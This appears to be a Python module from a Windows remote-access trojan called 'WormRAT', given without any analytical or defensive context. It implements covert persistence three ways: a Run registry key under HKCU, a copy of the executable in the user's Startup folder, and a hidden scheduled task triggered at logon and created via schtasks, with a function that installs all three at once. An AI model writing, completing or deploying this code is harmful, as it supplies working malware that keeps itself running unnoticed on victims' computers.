import os, sys, winreg, subprocess, tempfile, shutil
from pathlib import Path

def _exe_path() -> str:
    if getattr(sys, "frozen", False):
        return sys.executable
    return os.path.abspath(sys.argv[0])

def install_registry() -> bool:
    try:
        exe = _exe_path()
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                             r"Software\Microsoft\Windows\CurrentVersion\Run",
                             0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "WormRAT", 0, winreg.REG_SZ, f'"{exe}"')
        winreg.CloseKey(key)
        return True
    except Exception:
        return False

def install_startup() -> bool:
    try:
        exe = _exe_path()
        startup = Path(os.environ["APPDATA"]) / r"Microsoft\Windows\Start Menu\Programs\Startup"
        startup.mkdir(parents=True, exist_ok=True)
        dst = startup / "WormRAT.exe"
        if os.path.abspath(exe) != os.path.abspath(str(dst)):
            shutil.copy2(exe, str(dst))
        return True
    except Exception:
        return False

def install_task() -> bool:
    try:
        exe = _exe_path()
        xml = f"""<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>
  <Principals><Principal id="Author">
    <LogonType>InteractiveToken</LogonType>
    <RunLevel>LeastPrivilege</RunLevel>
  </Principal></Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <Hidden>true</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
  </Settings>
  <Actions Context="Author"><Exec><Command>{exe}</Command></Exec></Actions>
</Task>"""
        tmp = tempfile.mktemp(suffix=".xml")
        with open(tmp, "w", encoding="utf-16") as f:
            f.write(xml)
        subprocess.run(["schtasks", "/Create", "/TN", "WormRAT",
                        "/XML", tmp, "/F"], capture_output=True, timeout=30)
        os.remove(tmp)
        return True
    except Exception:
        return False

def install_all() -> dict:
    return {
        "registry": install_registry(),
        "startup": install_startup(),
        "task": install_task(),
    }
